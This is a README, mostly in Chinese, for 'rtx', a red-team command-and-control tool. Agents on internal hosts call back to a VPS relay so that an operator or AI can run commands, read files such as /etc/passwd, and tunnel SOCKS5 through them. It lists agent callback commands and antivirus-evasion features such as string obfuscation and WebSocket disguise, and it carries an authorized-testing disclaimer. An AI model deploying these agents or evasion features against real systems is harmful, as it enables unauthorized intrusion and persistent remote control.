# rtx — 反向 RPC 内网穿透执行器

**[English](README.md) | 中文**

一个 **反向 RPC 内网穿透执行器**：让本地的 AI / 终端像操作本地一样，在只有「已上线 agent」能访问的内网/隔离目标机器上执行命令、读写文件。

> ## ⚠️ 免责声明 / Disclaimer
>
> 本工具**仅限用于已授权的安全测试 / 红队演练 / CTF 竞赛 / 防御性安全研究与学习**。
> 使用者必须：
> - 事先取得目标系统所有者的**明确书面授权**；
> - 严格遵守测试授权范围与适用法律法规（如《网络安全法》《数据安全法》等）；
> - 对使用本工具造成的任何直接或间接后果自行承担全部责任。
>
> 作者不对任何未授权使用、滥用或违法行为负责。请勿将本工具用于任何非法目的。
> 如不同意以上条款，请勿下载、使用或分发本工具。

## 解决什么问题

打多层内网/隔离网络时，本机往往无法直接访问目标，只有已部署的内网机器（跳板）可达。传统做法是手动拼 `proxychains`、上传工具、来回搬运文件。rtx 把「在远程机器执行」变成一等能力：

```
本地（AI / 大脑）                  VPS（中转 server）              内网目标机器（agent）
  ├─ SSH 隧道 → 控制 API            ├─ 接收 agent 反连（公网）        ├─ reverse 回连
  └─ rtxctl / rtx_* 工具 ────────▶ └─ 任务路由 ──────────────────▶ └─ 原生命令执行
```

**设计要点**：
- **大脑在外部、执行器在内网**：API key / 模型推理不落地内网，内网 agent 不需要出网到模型 API
- **执行器 ~5.4–6.7MB 静态二进制（视平台）**：Go 标准库 + vendor yamux（MPL-2.0），离线可复现构建，Linux / Windows / macOS / ARM 全平台
- **Reverse RPC**：agent 主动回连，穿透 NAT 和多层隧道，断线自动重连（随机 jitter）
- **AI 远程执行**：agent 作为 AI 的执行端——命令在目标机器上执行（Unix 为 `/bin/sh -c`；Windows 用内嵌 busybox 的 `sh -c`，不可用时回退 `cmd /c`），结果直接回到本地
- **自带穿透（v1.5，SOCKS5）**：复用已有控制连接做多路复用（yamux），**监听开在控制侧** —— 目标机**不开新端口、不落新二进制、不新增连接**；支持 `socks5h`（域名由 agent 侧解析）；无出网主机可用 `rtx socks -expose`（v1.6，跳板侧暴露）+ `-proxy socks5://<跳板>:1080 -tls -pin` 逐层接入

## 组件

| 组件 | 说明 |
|---|---|
| `agent` | 执行器：反连 server，执行 exec/read/write/list/info/upload/download/kill、后台任务（execbg/bgstatus/logtail/bgcancel）与 SOCKS5 穿透任务（socks/socksexpose）；回连支持 TCP/TLS/ws/wss；Windows 版内嵌 busybox（Unix 语法执行） |
| `server` | 控制器：agent 注册管理 + 控制 HTTP API + 任务路由 |
| `rtx` | CLI：通过控制 API 派发任务 |
| `rtxctl` | 便捷封装：token 管理、默认 agent、enter/exit/connect（TUI 选节点） |
| `rtx_ui.py` | 节点连接选择器（仿 VS Code Remote 的 TUI） |
| `rtx_mcp_server.py` | Claude Code / MCP 客户端工具（rtx_ls/rtx_enter/rtx_exec/…/rtx_socks_up，共 16 个） |

## 快速开始

```bash
# 构建（标准库 + vendor yamux，离线可构建）
go build -ldflags="-s -w" -trimpath -o bin/server ./cmd/server
go build -ldflags="-s -w" -trimpath -o bin/rtx ./cmd/rtx
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -ldflags="-s -w" -trimpath -o bin/agent-linux-amd64 ./cmd/agent

# 1. VPS 上起 server（中转控制器）
#    :9000 接收 agent 反连（公网，云安全组放行）；--ctrl 127.0.0.1:9001 把控制 API 仅绑在回环
RTX_TOKEN=<强随机token> ./server -l :9000 --ctrl 127.0.0.1:9001   # 或 -tf <文件>；-t 会进 ps cmdline

# 2. 本地隧道接控制 API
ssh -N -f -L 9001:127.0.0.1:9001 root@<vps>

# 3. 内网机器部署 agent（单静态文件；预编译包见 GitHub Releases）
RTX_TOKEN=<token> ./agent-linux-amd64 -c <vps>:9000 -i <唯一机器名> -q
#   token 三种传法（按隐蔽性排序）：RTX_TOKEN=<t>（推荐） > -tf <文件> > -t <t>（进 ps cmdline）
#   目标机上任何用户都能读 /proc/<pid>/cmdline ⇒ 部署脚本别写 -t

# TLS 加密信道（v1.1，agent 直连公网时推荐）:
#   server 加 -tls → 自动生成证书并打印 pin(fp)；agent 加 -tls -pin <fp> 回连（证书指纹校验防中间人）
RTX_TOKEN=<token> ./server -l :9000 --ctrl 127.0.0.1:9001 -tls
RTX_TOKEN=<token> ./agent-linux-amd64 -c <vps>:9000 -i <name> -tls -pin <server打印的fp>

# Windows 目标注意: agent 内嵌 busybox — 用 Unix 语法执行命令（ls/cat/grep/wget/管道），
#   路径用 C:/正斜杠（如 C:/Windows/Temp，非 /tmp /c/）；Windows 原生 exe（ipconfig 等）可透传

# WebSocket 回连（v1.2，HTTP 白名单/DPI 只放 HTTP 的出网环境）:
#   server：-wsl :19080 监听 ws；加 -tls 变为 wss；agent 用 -c ws:// / -c wss:// 反连
RTX_TOKEN=<token> ./server -l :9000 --ctrl 127.0.0.1:9001 -wsl :19080
RTX_TOKEN=<token> ./agent -c ws://<vps>:19080 -i <name>                         # ws（明文）
RTX_TOKEN=<token> ./server -l :9000 --ctrl 127.0.0.1:9001 -wsl :19080 -tls      # wss
RTX_TOKEN=<token> ./agent -c wss://<vps>:19080 -i <name> -tls -pin <fp>         # wss（TLS）

# 4. 本地操作（rtxctl 已封装 token/默认 agent）
rtxctl connect          # TUI 选节点 → 进入执行环境
rtxctl ls               # 在线 agent
rtxctl exec -cmd "whoami"
rtxctl read -path /etc/passwd
rtxctl upload -path /tmp/x -file ./本地
```

### 长任务与穿透

以下 `rtxctl` 示例假定已设置默认 agent（`rtxctl use <agent>` 或 `rtxctl connect`）；直接调 `rtx` 时需自备 `-ctrl` 与 `RTX_TOKEN`。

```bash
# 后台任务（Phase B）—— 长命令立即返回 bg id
rtxctl bgexec -cmd "<长任务命令>"                  # 打印 bg id
rtxctl bgstatus -bgid <bg-id> -limit 4096        # 状态 + exit code + stdout/stderr 尾部
rtxctl bgcancel -bgid <bg-id>                    # 终止后台进程

# 经 agent 网络的 SOCKS5 穿透（默认监听开在控制侧）
rtxctl socks -agent <id> -listen 127.0.0.1:1080
rtxctl socks -list
rtxctl socks -stop <mux>
# -expose 把监听改到 agent 本机（仅用于打穿无出网主机）
```

MCP 等价工具：`rtx_bgexec` / `rtx_bgstatus` / `rtx_bgcancel` 与 `rtx_socks_up`（`mode=ctrl|expose`）/ `rtx_socks_down` / `rtx_socks_list`。

## 实战链路：本地模型 + 内网目标 + VPS 中转（最常见用法）

AI/大模型跑在本地（密钥、推理在本地），目标在内网（只有部署的 agent 够得到），用一台公网 VPS 做中转控制。**模型推理与控制是两条独立流**：推理流本地直连公网模型 API；控制流经 VPS 中转（VPS 只跑 server，不跑模型、不存密钥）。

```
本地 AI ──模型API──▶ 公网（推理，不经 VPS）
本地 AI ─SSH隧道─▶ VPS server ─▶ 内网 agent ─▶ 目标执行（控制，经 VPS）
```

### 搭建（5 步）

```bash
# 1) VPS 起 server（C2 中转）— 云安全组放行 9000
TOKEN=$(openssl rand -hex 16)
RTX_TOKEN="$TOKEN" ./server-linux-amd64 -l :9000 --ctrl 127.0.0.1:9001 -tls   # WS 加 -wsl
# 2) 本地接控制面
ssh -N -f -L 9001:127.0.0.1:9001 root@<vps>
# 3) 本地配置
rtxctl init --ctrl http://127.0.0.1:9001 --token "$TOKEN"
# 4) 内网目标部署 agent（单文件，架构对应产物）
RTX_TOKEN="$TOKEN" ./agent -c <vps>:9000 -i <名> -tls -pin <server打印fp> -q   # 或 -tf /root/.rtx_token
# 5) 本地操作（AI 经 rtx_* 工具/rtxctl 控制内网机）
rtxctl ls && rtxctl exec -cmd "whoami"
```

内网 agent 反连方式按出网环境自选：**TCP**（默认）/ **TLS**（`-tls -pin`）/ **ws|wss**（HTTP 白名单/DPI，`-c ws://`）；多层内网可用 rtx 自带的 SOCKS5 穿透（跳板 `rtx socks -expose`，再 `-proxy socks5://<跳板>:1080 -tls -pin`），若已习惯 Stowaway 递送端口也仍可用。Windows agent 内嵌 busybox（Unix 语法）。

### 排障要点
- `rtxctl ls` 空 → 查本地隧道、VPS server、token
- agent 不上线 → 查内网到 VPS 出网、token、TLS pin
- 模型不工作 → 与 rtx 无关，查本地到模型 API（链路独立）

## 远程可达性场景

- 本机访问不到目标、上线 agent 可达 → 把 agent 部署到可达机器，AI 全部操作穿透到该机器
- **目标能直连本机（同 VPN / 本机有公网 IP）→ 无需 VPS**：本机直接起 server（`--ctrl 127.0.0.1:9001`），agent `-c <本机IP>:<port>` 反连。验证可达性须从**目标侧** `nc -z`（本机测自己 VPN/tun IP 会假阴性，见「安全」）
- 多层内网 → agent 经隧道端口映射 / socks5（`-proxy`）反连
- 集成 AI → Claude Code MCP（`rtx_mcp_server.py`），AI 直接调用 rtx_* 工具在 agent 上执行

## 构建产物

六平台发布包（stripped）：darwin-amd64 / darwin-arm64 / linux-amd64 / linux-arm64 / windows-amd64 / windows-arm64。每包含 `agent`（~5.4–6.7 MB）、`server`（~6.5–7.3 MB）、`rtx`（~5.9–6.6 MB）与 `PLATFORM.txt`。
（`-ldflags="-s -w"` + CGO=0 + 标准库 + vendor yamux；v1.5 起 yamux vendor 使体积较早期 ~3MB 增长，早期「3MB」卖点已过时）

## 安全

- 控制 API **默认不是仅本地回环**：`--ctrl` 默认 `:9001`（所有网卡）→ 务必传 `--ctrl 127.0.0.1:9001` 并经 SSH 隧道访问；切勿暴露控制 API
- agent 注册需 token 认证
- **TLS 加密信道（v1.1）**：server `-tls` 自签证书 + agent `-tls -pin <fp>` 证书指纹校验
- **静态特征加固（v1.1）**：module 路径中性化、关键字符串异或混淆、flag 帮助文本静默化（agent）
- 行动注意：EDR 环境部署 agent 走合法通道；用后 kill + 清理残留

### 实战 OPSEC 注意事项（2026-11 实证，HTB Takeoff 本机作 server）

- ⚠️ **ctrl 绑 0.0.0.0 = 被控目标反打你的 C2**：目标 root 既能从 agent 进程 `ps` 读到 token，又能反连 ctrl 端口 → 可控制/杀死你的 agent、或把 C2 当跳板打你内网。务必绑 127.0.0.1（实测：目标 `nc -z <本机VPN-IP> <ctrl-port>` = REACHABLE、`curl` 返回 404）。
- **token 走 `RTX_TOKEN` 环境变量（或 `-tf <文件>`），禁用 `-t`**：`-t` 使 token 出现在 agent 进程 `ps` 命令行（实测明文可见）；systemd unit 用 `Environment=RTX_TOKEN=...` + ExecStart 不带 `-t`。`-tf` 从文件读（去空白），cmdline 里同样没有 token。2026-11-09 实测：用 `RTX_TOKEN` 时 `/proc/<pid>/cmdline` 里 **0** 个 32 位十六进制串。
- **agent id 每进程唯一**：server 按 id 注册、后连覆盖前者（last-writer-wins）；复用 id 会在 kill 任一进程后误判整个 id offline。
- **通过 C2 通道清理该通道自身进程，用具体 PID**：宽 `-f` pattern（如 `pkill -f rtxa`）会匹配到 agent 自身 → exec timeout 自残。
- **验证可达性从目标侧验**：本机 `nc <自己VPN/tun IP>` 可能假阴性（macOS 对本机→自己 tun IP 不本地回环），须从 agent 侧 `nc -z <server-IP> <port>` 确认。
- **绑端口前先 `lsof`**：常见被占端口（9000/8080 等）会撞车。

## Changelog / 更新记录

### v1.7.1（2026-12）
- **构建脚本修复（无运行时改动）**：`build_all.sh` 对两个 Windows 包误报 `No such file or directory`——`cd dist` 后体积查询仍用 `../<name>.zip`（仓库根），现改为当前目录；末尾产物列表也一并修正。二进制与 v1.7 同源重建。

### v1.7（2026-12）
- **静态 token 文件（`-tf <file>`）**：agent 与 server 可从文件读取 token（自动 trim），优先级 **`-tf` > `-t` > `RTX_TOKEN`**，部署时不再需要把 token 放到进程命令行（避免被本机其它用户经 `ps` / `/proc/<pid>/cmdline` 读取）。`-t` 继续兼容。
- **工具链 token 传法统一**：`rtxctl` 与 MCP server 全程用 `RTX_TOKEN=` 传 token（不再用 `-t`）；README / README_ZH / AGENTS / CLAUDE 同步更新。
- **仓库卫生与重建**：本地 `.pi/` 工具数据加入 gitignore；六平台产物（darwin/linux/windows × amd64/arm64）重新构建，协议零改动。

### v1.6（2026-10）
- **无出网主机的 N 跳串联**（`rtx socks -expose`）：所在网段无出网的机器，现在可**经上一层跳板的 SOCKS 监听**被控，全程零第三方隧道工具。`-expose` 让跳板 agent **在自己网络里**开监听（`TaskSocksExpose`，复用已有 `internal/relay`），内网主机即可 `-proxy socks5://<跳板>:1080` 回连；MCP `rtx_socks_up` 增加 `mode`（`ctrl` | `expose`），工具总数不变（16）。
- **代价明写不藏**：`-expose` 是**唯一会在目标机开监听端口**的模式 —— 只绑内网网关/网段地址（**勿 0.0.0.0**），用完 `rtx socks -stop <mux>`；默认的控制侧监听仍是"目标机零新增端口"。
- **真实无出网环境端到端验证**（docker `--internal`，每一跳都 TLS+pinning）：容器既到不了 1.1.1.1、也**直连不到控制器**（`Network is unreachable`），但其 agent 仍经跳板暴露的 SOCKS **成功上线**；3 跳取内网服务 = HTTP 200 / 6,205,600 B / 1.91 s，两端 sha256 **逐字节一致**，而控制器所在主机直连该内网地址 = 000 超时。多一跳的开销落在测量噪声内（同文件同 server：2 跳 1.95–2.13 s vs 3 跳 1.11–1.76 s）。
- **明文门禁实战生效**：首次 N 跳尝试被 rtx 自己的 fail-closed 门禁拦下（`-proxy` 必须配 `-tls -pin`）—— 对"中转跳板可见明文"的链路，这正是预期行为。

### v1.5（2026-10）
- **原生 SOCKS5 穿透**（`rtx socks` + 3 个新 MCP 工具，共 16 个）：在已有控制连接上多路复用一条 yamux 会话（`internal/link` 把消息链路适配成 `net.Conn`），每条接入的本地连接 = 一条流 = 一次由 agent 侧 `internal/relay` 处理的 SOCKS5 会话。**监听开在控制侧** ⇒ 目标机不开新端口、不新增连接、不落第三方二进制；保留 `socks5h` 语义（域名由 agent 侧解析）。真实环境端到端验证：Mac → VPS 控制器 → 隔离内网里的 agent → 容器，全程零第三方隧道工具。
- **多层串联缺陷修复**：`ws://` / `wss://` 分支原先**完全绕过 `-proxy`**（实测：SOCKS 代理 0 条 CONNECT 而 agent 仍上线 = 静默失效；在无出网主机上表现为无限重连循环）。`ws.Dial` 拆出 `HostPort` / `DialConn`，agent 先经代理拨号，TLS 端到端穿透跳板。
- **明文门禁（fail-closed）**：`-proxy` 现在强制要求 `-tls -pin` 且拒绝 `ws://`（ws 分支不使用 `-tls`），串联流量不可能静默明文。
- **凭据**：agent / server / rtx 与 `rtxctl` 全面支持 `RTX_TOKEN` 环境变量，token 不再出现在进程命令行；`-t` 仍兼容。
- **依赖**：vendor 入库 `hashicorp/yamux`（MPL-2.0，随附 LICENSE）。构建保持离线可复现（`-mod=vendor`，`GOPROXY=off` 实测通过）。代价：agent 二进制 +116 KB（+2.1%）。
- **回归护栏**：`internal/link` 的入站数据进有界缓冲，溢出时**显式失败该通道**而非反压消息循环——实测隧道推 97 MB 时控制消息仍在微秒级（真实环境 20MB 满载跨两跳 WAN：p50 为空载的 1.23×，零超时）。

### v1.4（2026-09）
- **异步任务执行（Phase A）**：agent 消息循环不再被长 `TaskExec` 阻塞——`runTask` 在 goroutine 里跑，主循环立即继续 `Recv`，长编译/安装/扫描期间 `rtx_read` / 其它 `rtx_exec` 仍可响应。`sync.Mutex` 保护 `link.Send`，避免并发回传结果交错损坏 4 字节长度前缀帧。零协议改动——server `dispatch` 本就按 `TaskID` 路由 result（`pending sync.Map`），乱序回传被正确投递。
- **后台任务原语（Phase B）**：4 个新 task 类型（协议扩展，向后兼容——旧 agent 走 default 返回 "unknown task"，不崩溃），覆盖长任务全生命周期：
  - `execbg`——派发即返回 bg id；exec 在 goroutine 里跑；stdout/stderr 流入定容 `ringBuffer`（256KB/64KB），内存封顶、不撞 proto 64MB 上限。
  - `bgstatus`——查状态（running/done/failed）+ exit code + stdout/stderr 尾部（默认 4KB，`-limit` 可配）。
  - `logtail`——仅取尾部，增量轮询。
  - `bgcancel`——杀后台进程；立即置 finished/exit=-1（无 status 轮询竞态）。
  - MCP 工具 `rtx_bgexec` / `rtx_bgstatus` / `rtx_bgcancel`；`bgexec` 秒回，长任务期间 MCP 层不阻塞。
- **bug 修复**：`rtx_enter` utf-8 崩溃——rtxctl `$AG` 紧跟全角`（`(U+FF08, 0xef..)，`set -u` 把 0xef 字节黏到变量名触发 `AG\xef: unbound variable`→stderr→MCP text 解码炸；改 `${AG}` 花括号隔离。`rtx_write` content 分支先 base64 再传（agent `TaskWrite` 期望 base64，原文导致 "illegal base64 data"）。MCP server 加 `encoding="utf-8", errors="replace"` 纵深防御。
- **全平台构建矩阵**：darwin/linux/windows × amd64/arm64 预编译发布包，每包含 agent + server + rtx。

### v1.3（2026-09）
- **AI agent 接入（Codex / Claude Code / OpenCode）**：开箱即用的项目配置，三种编码 agent 都能在本仓库内工作并驱动 rtx agent：
  - `AGENTS.md` —— **Codex** 与 **OpenCode** 共用的项目指南（架构 / 构建 / 约定 / 授权边界）
  - `CLAUDE.md` —— **Claude Code** 项目指南
  - `opencode.json` —— **OpenCode** 配置：`build` 主 agent（自动放行 `go build`/`go vet`/`gofmt`/`git`）+ rtx MCP 注册
  - Claude Code 的 MCP 采用**全局注册**（user scope，`~/.claude.json`），因此 `rtx_*` 工具在**任意项目**中均可用，而非仅限本仓库
- **`rtx_mcp_server.py` 补入仓库**：README 中已介绍但仓库缺失的 stdio MCP 服务器（暴露 `rtx_ls` / `rtx_enter` / `rtx_exec` / `rtx_read` / `rtx_write` / `rtx_list` / `rtx_upload` / `rtx_download` / `rtx_info` / `rtx_exit`，共 10 个工具）现已随项目分发（纯标准库，无第三方依赖）。

### v1.2（2026-09）
- **WebSocket 自包含回连（ws:// / wss://）**：agent 无需额外落地隧道工具即可伪装 HTTP/WebSocket 流量反连，穿透「只放行 HTTP」的出口白名单/DPI 环境；wss（WS over TLS，沿用 `-tls -pin` 证书指纹校验）提供加密信道。多级内网仍可叠加 Stowaway 递送端口。
- **Windows agent 内嵌 busybox**：Windows 目标上可用 **Unix 语法**执行命令（`ls`/`cat`/`grep`/`sed`/`wget`/管道/`for` 循环），路径用 `C:/正斜杠`（`$TEMP` 可用），替代低效的 PowerShell/cmd 语法；Windows 原生 exe（`ipconfig`/`netstat` 等）经 busybox sh 自动透传。
- **执行语义修正**：`rtxctl` 去掉与本地 Kali 执行后端的桥接——agent 命令一律按 agent **原生系统**执行（Unix=`/bin/sh` / Windows=busybox sh 或 cmd），不再假设 Kali 语义；需要 Kali 工具链时经本机 Kali 环境。

### v1.1（2026-09）
- **TLS 加密信道**：server `-tls` 自动生成自签证书并打印证书指纹（`pin(fp)`）；agent `-tls -pin <fp>` 回连，证书指纹校验防中间人/嗅探。直连公网 server 时建议启用（走已有加密隧道时可作纵深）。
- **静态特征加固**（降低 AV/YARA 签名命中面）：
  - module 路径中性化（`rtx` → 中性名），二进制不再暴露项目标识
  - 关键字符串异或混淆运行时解密（shell 路径 / 错误串 / 协议标记等）
  - flag 帮助文本静默化（`-h`/参数错误不再输出说明）
- **文档**：新增 `README_EN.md`（英文版）

### v1.0（初始）
- 反向 RPC 执行器：agent / server / rtx CLI / rtxctl / rtx_ui（TUI 节点选择）
- 多平台静态二进制（linux/windows/darwin, amd64/arm64）

## Credits / 致谢

- 感谢 [lanyi1998](https://github.com/lanyi1998) —— 本项目 `rtxctl connect` 的连接选择器界面灵感来自其 [pi-remote](https://github.com/lanyi1998/pi-remote) 项目（Saved remote connections 交互范式）。

## License

MIT
